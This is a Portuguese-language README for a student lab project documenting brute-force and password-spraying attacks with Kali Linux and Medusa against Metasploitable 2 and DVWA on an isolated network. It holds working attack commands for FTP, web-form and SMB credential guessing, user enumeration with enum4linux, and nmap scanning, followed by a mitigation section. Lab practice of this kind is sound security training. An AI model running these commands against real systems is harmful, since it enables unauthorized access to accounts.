

# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

## Sobre o projeto

Este projeto documenta a execução de simulações de ataques de força bruta e password spraying utilizando Kali Linux e a ferramenta Medusa em um ambiente de laboratório isolado. O objetivo é praticar técnicas de auditoria de credenciais, validação de acessos e análise de vulnerabilidades em serviços de rede (FTP, HTTP e SMB).

> **Aviso ético:** Todos os testes foram executados exclusivamente em máquinas virtuais locais (Kali Linux e Metasploitable 2) em uma rede isolada (host-only), sem acesso à internet ou a sistemas de terceiros.

## Objetivos

- Configurar um ambiente de laboratório isolado no VirtualBox.
- Executar ataques simulados de força bruta em FTP.
- Automação de tentativas de login em formulário web (DVWA).
- Executar password spraying em SMB com enumeração de usuários.
- Documentar wordlists, comandos, validação de acessos e recomendações de mitigação.

## Configuração do ambiente

O ambiente consiste em duas VMs no Oracle VirtualBox conectadas via interface host-only:

1. Atacante: Kali Linux.
2. Alvo: Metasploitable 2.

 ## Passo a Passo

1. Instalar as VMs no VirtualBox.
2. Configurar a rede de ambas as VMs em Host-only Adapter (Placa de rede exclusiva de hospedeiro).
    - ![configuração de rede no Virtual Box](images/vbRede.png)
3. Identificar e anotar o IP da máquina Metasploitable 2 (192.168.56.101):

```bash
# Executar na Metasploitable 2
ip a 
```
Evidência:
- ![retorno do ip a - comando para descobrir IP ](images/vbMetaIp.png)

    


## Simular ataques de força bruta.

### 1. Ataque FTP(Porta 21)

1. Na VM kali linux utilizando o endereço IP que conseguimos da Metasplotable, realizaremos um ping para certificarmos Validar conectividade com o alvo;
2. Em sequencia Mapear portas e versões com nmap -sV (vsftpd 2.3.4, OpenSSH 4.7p1, Apache 2.2.8, Samba 3.X - 4.X).
3. E ftp que abre um cliente FTP interativo contra a porta 21 voltando um pedido de usuário/senha;
4. Por fim o comando "quit" para sair da interação ftp.
5. Criar dois arquivos um de usuários e outro de senhas comuns
6. Usar o medusa no módulo ftp e validar o acesso obtido via ftp.


**Comandos utilizados**

```bash
ping -c 3 192.168.56.101
```
![O retorno do ping](images/vbKali1.png)

```bash
nmap -sV -p 21,22,80,445,139  192.168.56.101
```
Evidência:
![O retorno do nmap](images/vbKali2.png)

```bash
ftp 192.168.56.101
```
Evidência:
![O retorno do ftp](images/vbKali3.png)

```bash
quit
```

Criação das listas de usuários e senhas:
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
Evidência:
![O retorno do echo](images/vbKali4.png)

Após a identificação das credenciais válidas, o acesso ao serviço FTP foi validado novamente:
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
![O retorno do echo](images/vbKali5.png)

```bash
ftp 192.168.56.101
```
![O retorno do ftp agora já com login e senha descobertos](images/vbKali6.png)


**Resultado**

O acesso FTP foi validado com as credenciais identificadas durante o teste, demonstrando a importância de senhas fortes e de controles de autenticação mais restritivos.


### 2. Ataque ao DVWA
O DVWA (Damn Vulnerable Web Application) é uma aplicação web criada intencionalmente com vulnerabilidades para fins educacionais.

Neste laboratório, a aplicação estava disponível no endereço:
http://192.168.56.101/dvwa/login.php

Identificação do Formulário:

Primeiro, inspecionamos o formulário de login no DVWA para identificar o os campos de autenticação, como:

- username
- password
- botão Login

Após realizar uma tentativa de login, foi possível observar a requisição enviada pelo navegador e utilizar essas informações para compreender o funcionamento do formulário de autenticação.

Evidência:
![Análise da requisição de login](images/dv1.png)

Com base nesses dados coletados devemos criar wordlists - listas de nomes de usuarios e senhas comuns e então executar o medusa para simular combinações de acesso

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
Evidência:
![Criação dos .txt](images/dv2.png)


Execução do Ataque com Medusa
O Medusa permite enviar dados POST para formulários web usando o módulo http-form.

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \ 
-m PAGE:'/dvwa/login.php' \ 
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \ 
-m 'FAIL=Login failed' -t 6
```
Evidência:
![Usa os wordlists para ataques de ](images/dv4.png)

Agora é só acessar o Site DVWA

**Resultado**

 Identificação de credenciais válidas para o painel administrativo do DVWA (ex: admin / password).


### 3. Enumeração SMB e Password Spraying

O Password Spraying é uma técnica de força bruta que testa uma única senha contra vários usuários, reduzindo a chance de bloqueio de conta.

Enumeração de Usuários

**Comandos utilizados**

Antes do teste de spraying, foi realizada a enumeração de usuários disponíveis no serviço SMB.

Comando utilizado:
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
``` 

Para consultar o conteúdo coletado:
```bash
less enum4_output.txt
```

Também foi criada uma lista simples de usuários e senhas para a simulação:
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```
```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Execução do password spraying
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -T 50
```

Evidência:
![Usa os wordlists para ataques de ](images/sbm1.png)
![Usa os wordlists para ataques de ](images/sbm2.png)

**Resultado**

A técnica de password spraying permitiu testar combinações de autenticação no serviço SMB com base na enumeração prévia de usuários.


## Evidências

As imagens utilizadas neste relatório estão organizadas na pasta images/ e servem como documentação visual dos testes realizados, incluindo:

- configuração das máquinas virtuais;

- execução dos comandos;
- resultados dos ataques simulados;
- validação dos acessos.

## Medidas de mitigação

Com base na simulação realizada, as seguintes práticas ajudam a reduzir o risco de ataques de força bruta:

- utilização de senhas fortes e únicas;
- bloqueio temporário após múltiplas tentativas de login;
- autenticação multifator (MFA), quando aplicável;
- monitoramento de logs e alertas de autenticação;
- limitação de tentativas por IP ou por usuário;
- desabilitação de serviços desnecessários;
- restrição de acesso a serviços apenas dentro de redes confiáveis;
- atualização e hardening dos serviços expostos.

## Aprendizados

Durante este desafio, foi possível compreender:

- como funcionam ataques de força bruta e password spraying;
- o uso do Medusa em diferentes serviços;
- a importância da enumeração de serviços antes de um teste;
- o impacto de políticas fracas de senha;
- a relevância da documentação técnica em atividades de segurança ofensiva controlada.

## Conclusão

A atividade reforça a importância da segurança de credenciais, da configuração adequada de serviços e da aplicação de medidas de mitigação contra ataques de autenticação.

